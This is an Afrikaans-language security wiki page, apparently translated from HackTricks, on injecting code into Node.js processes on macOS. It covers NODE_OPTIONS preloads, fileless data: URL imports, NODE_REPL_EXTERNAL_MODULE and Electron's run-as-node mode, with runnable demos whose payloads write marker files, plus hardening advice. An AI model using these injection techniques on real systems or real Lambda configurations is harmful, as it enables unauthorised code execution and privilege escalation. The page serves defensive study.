# <span class="translation-source-anchor" id="macos-nodejs-applications-injection"></span>macOS Node.js-toepassingsinspuiting

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Oorsig

As ’n aanvaller die omgewing kan beheer van ’n proses wat uiteindelik **Node.js** begin (die `node`-binêre lêer direk, of enige Node-gebaseerde CLI soos `npm`, `npx`, `yarn`, `pnpm`, `eslint`, `tsc`, `next`, …), kan verskeie omgewingsveranderlikes die looptyd dwing om aanvallerbeheerde JavaScript te **laai en uit te voer voordat die teikenprogram begin**. Dit is ’n kode-uitvoeringsprimitief wat gelykstaande is aan die `PERL5OPT`/`RUBYOPT`/`_JAVA_OPTIONS`-families vir ander looptye.

Die voorafgelaaide kode loop **in dieselfde proses** met dieselfde UID, omgewing, lêerbeskrywers en regte as die slagoffer, en is dus ’n eenvoudige inspuitings-/voorregte-eskalasievektor wanneer ’n proses met hoër regte Node begin met ’n geërfde of deur ’n aanvaller beïnvloede omgewing.

## <span class="translation-source-anchor" id="node_options----require-file-backed"></span>`NODE_OPTIONS` — `--require` (lêergebaseer)

`NODE_OPTIONS` word ontleed asof die inhoud daarvan ekstra opdragreëlvlae is. `--require` (`-r`) laai ’n CommonJS-module vooraf **voor** die toegangspunt, sodat die kode op die boonste vlak eerste loop.<sup>[[1]](#references)</sup>

```bash
# Target script
echo "console.log('target script ran')" > /tmp/victim.js

# Attacker-controlled preload module
echo "require('fs').writeFileSync('/tmp/node-require-executed','x'); console.log('[require preload]')" > /tmp/preload.js

NODE_OPTIONS="--require /tmp/preload.js" node /tmp/victim.js
# [require preload]
# target script ran
```

## <span class="translation-source-anchor" id="node_options----import-with-a-data-url-fileless"></span>`NODE_OPTIONS` — `--import` met ’n `data:`-URL (lêerloos)

Sedert **Node 20.6** aanvaar `--import` ’n `data:text/javascript,<code>`-URL, wat dit moontlik maak om ES-module-JavaScript **inlyn vooraf te laai, sonder ’n lêer op skyf of ’n modulegids**. Die kode moet **volledig URL-geënkodeer** wees (’n rou spasie of `#` kap die data-URL af en lewer ’n `SyntaxError`).<sup>[[1]](#references)[[2]](#references)</sup>

```bash
# Build a fully URL-encoded data: URL payload
node -e 'const js="import(\"fs\").then(f=>f.writeFileSync(\"/tmp/node-import-executed\",\"x\"));console.log(\"[import preload]\")"; console.log("data:text/javascript,"+encodeURIComponent(js))' > /tmp/dataurl.txt

NODE_OPTIONS="--import $(cat /tmp/dataurl.txt)" node /tmp/victim.js
# [import preload]
# target script ran
```

Dit is die tegniek wat in die wolk misbruik word, byvoorbeeld deur `NODE_OPTIONS` in ’n AWS Lambda-funksie se konfigurasie in te spuit (`lambda:UpdateFunctionConfiguration`, geen `iam:PassRole` nodig nie) om kode as die uitvoeringsrol te laat loop.

> [!TIP]
> `NODE_OPTIONS` kan **nie** kode direk uitvoer nie: vlae soos `--eval`/`-e`, `-p` of ’n skrippad word uitdruklik verwerp (`node: --eval is not allowed in NODE_OPTIONS`). Gebruik eerder `--require`/`--import` om na kode te verwys.

## <span class="translation-source-anchor" id="node_options--custom-loaders--other-startup-flags"></span>`NODE_OPTIONS` — pasgemaakte laaiers / ander opstartvlae

`NODE_OPTIONS` eerbiedig ook ander vlae wat die opstart beïnvloed en waarvan die newe-effek is dat aanvallerkode loop, byvoorbeeld ’n ESM-laaierhaak:

```bash
# Node >= 20.6 (loader hooks run in a separate thread)
NODE_OPTIONS="--import ./hooks.mjs" node app.mjs
# Older Node
NODE_OPTIONS="--experimental-loader ./hooks.mjs" node app.mjs
```

Enige Node-gebaseerde lanseerder wat ’n kindproses `node` begin, **dra gewoonlik `NODE_OPTIONS` oor**, sodat een inspuiting ’n hele gereedskapketting kan beïnvloed (`npm run …`, `npx`, bougereedskap, toetslopers, taalbedieners).

## `NODE_REPL_EXTERNAL_MODULE`

Wanneer Node ’n **interaktiewe REPL** begin, laai dit die module waarna `NODE_REPL_EXTERNAL_MODULE` verwys en voer dit die kode op die boonste vlak uit. Dit is nuttig wanneer die slagoffer ’n interaktiewe `node`/`node -i`-dop begin (ontwikkelingsgereedskap, instandhoudingskonsole).<sup>[[3]](#references)</sup>

```bash
echo "require('fs').writeFileSync('/tmp/node-repl-executed','x'); module.exports={};" > /tmp/replmod.js
printf '.exit\n' | NODE_REPL_EXTERNAL_MODULE=/tmp/replmod.js node -i
ls -la /tmp/node-repl-executed
```

> [!WARNING]
> `NODE_REPL_EXTERNAL_MODULE` word doelbewus **geïgnoreer** wanneer die [`kDisableNodeOptionsEnv`](https://nodejs.org/api/cli.html)-beskerming gebruik word om ’n kindproses te begin, maar ’n interaktiewe REPL wat direk begin word, eerbiedig dit.

## Electron (`ELECTRON_RUN_AS_NODE`)

Electron-toepassings stel die volledige Node-looptyd weer bloot wanneer dit met **`ELECTRON_RUN_AS_NODE=1`** begin word; op daardie punt is al die `NODE_OPTIONS`-vektore hierbo van toepassing op die (dikwels ondertekende/van regte voorsiene) Electron-binêre lêer. Sien:

{{#ref}}
macos-electron-applications-injection.md
{{#endref}}

## <span class="translation-source-anchor" id="other-js-runtimes"></span>Ander JS-looptye

- **Bun** lees `NODE_OPTIONS` vir versoenbaarheid en ondersteun sy eie `--preload` (konfigureerbaar deur `bunfig.toml`).
- **Deno** eerbiedig nie `NODE_OPTIONS` nie; dit vereis eerder eksplisiete vlae (`--import`, `--preload`), en is dus nie kwesbaar vir ’n geërfde `NODE_OPTIONS` nie.

Bevestig altyd die presiese runtime en weergawe, aangesien die aanvaarde vlae tussen vrystellings verander.

## <span class="translation-source-anchor" id="hardening"></span>Verharding

- Verwyder `NODE_OPTIONS`, `NODE_REPL_EXTERNAL_MODULE` en `ELECTRON_RUN_AS_NODE` uit die omgewing voordat Node vanuit ’n konteks met meer voorregte geloods word; begin kinderprosesse met ’n skoongemaakte omgewing.
- Behandel die vermoë om ’n teiken se omgewing in te stel (konfigurasie-inspuiting, `launchd`/`launchctl setenv`, plist/`EnvironmentVariables`, CI-veranderlikes, Lambda-/houerkonfigurasie) as gelykstaande aan kode-uitvoering in enige Node-proses wat dit begin.
- Monitor prosesuitvoering vir hierdie veranderlikes op dieselfde manier as wat [Shield](https://github.com/theevilbit/Shield) waarskuwings oor `ELECTRON_RUN_AS_NODE` en dyld-inspuitingsveranderlikes gee.

## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [Node.js CLI-dokumentasie — `NODE_OPTIONS`, `--require`, `--import`](https://nodejs.org/api/cli.html#node_optionsoptions)
- [2] [Node.js ESM — `--import` en `data:`-URL’s](https://nodejs.org/api/esm.html#data-imports)
- [3] [Node.js REPL — `NODE_REPL_EXTERNAL_MODULE`](https://nodejs.org/api/repl.html#environment-variable-options)

{{#include ../../../banners/hacktricks-training.md}}
